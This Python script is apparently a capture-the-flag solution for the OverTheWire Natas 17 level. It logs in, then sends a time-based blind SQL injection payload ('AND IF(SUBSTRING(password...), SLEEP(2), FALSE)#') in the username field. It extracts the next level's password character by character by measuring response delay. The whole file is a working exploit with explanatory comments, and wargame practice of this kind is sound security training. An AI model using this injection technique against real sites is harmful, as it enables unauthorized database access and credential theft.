import requests
import string

# Function to run our code so we can safely fail or succeed.
def main():
    # The URL for the level we need to run this on.
    url = 'http://natas17.natas.labs.overthewire.org'
    # The username and password for this level. I'm leaving the password blank so be sure to fill this out!
    username = 'natas17'
    password = ''# Replace this with the password from the previous level.
    
    # Try to open and log in to the website.
    resp = requests.get(url, auth=(username, password))
    # Let the user know if we were able to log in to the website.
    if resp.status_code == 200:
        print("Authentication Successful!")
    else:
        print("Authentication Failed.")
        # If we didn't log in stop the program.
        return 1
    # Create a variable with upper and lower case letters + numbers to test with.
    checkc = string.ascii_letters + string.digits
    # Declare an empty string for the password we want.
    nataspass = ''
    # The numerical place on the password string we are checking so 1 is the first character, 2 is the second, etc.
    substrlen = 1
    # Control if we are still trying to find the password or not.
    findPass = True
    # Create a session this will persist so we can send multiple requests with the same session rather than creating a new one for every post call.
    session = requests.Session()
    # While we are still finding the password stay in here.
    while(findPass):
        # Loop through the range of every character we want to test.
        for x in range(len(checkc)):
            # The payload we are sending with our post call. This is the query we input into the username field on the website.
            # We pass nataspass+checkc[x] because we want to test the value we know to be in the password PLUS the new character we are checking against.
            payload = {"username": 'natas18" AND IF(SUBSTRING(password,1,{}) LIKE BINARY \'{}\', SLEEP(2), FALSE)#'.format(substrlen, nataspass+checkc[x])}
            # Print some feedback so we know it's working.
            print("Testing Input ", nataspass+checkc[x])
            # Send our payload to the website to test again. Essentially it is filling out the username text input.
            post = session.post(url, data=payload, auth=(username, password))
            # Check if the character we are checking against is in the password.
            if post.elapsed.total_seconds() > 2:
                # Let the user know we found a letter.
                print("Found letter ", checkc[x])
                # Append it to our final password variable.
                nataspass += checkc[x]
                # Increment the substrlen so we can check the next character value.
                substrlen += 1
                # Break so we start the for loop over again.
                break
            # If we've checked all the characters in one loop we can assume we've found the password because it was unable to find any valid characters.
            # I could check whether nataspass' length is 32, but who knows if 32 will always be a valid check.
            if x >= len(checkc) - 1:
                # Print out the password for the user.
                print("Password should be ", nataspass)
                # Set findPass to false because we are not finding the password anymore.
                findPass = False
                # Break out of the loops.
                break
    # Return 0 as success.
    return 0

# Entry point.
if __name__ == '__main__':
    # Call our main function.
    main()

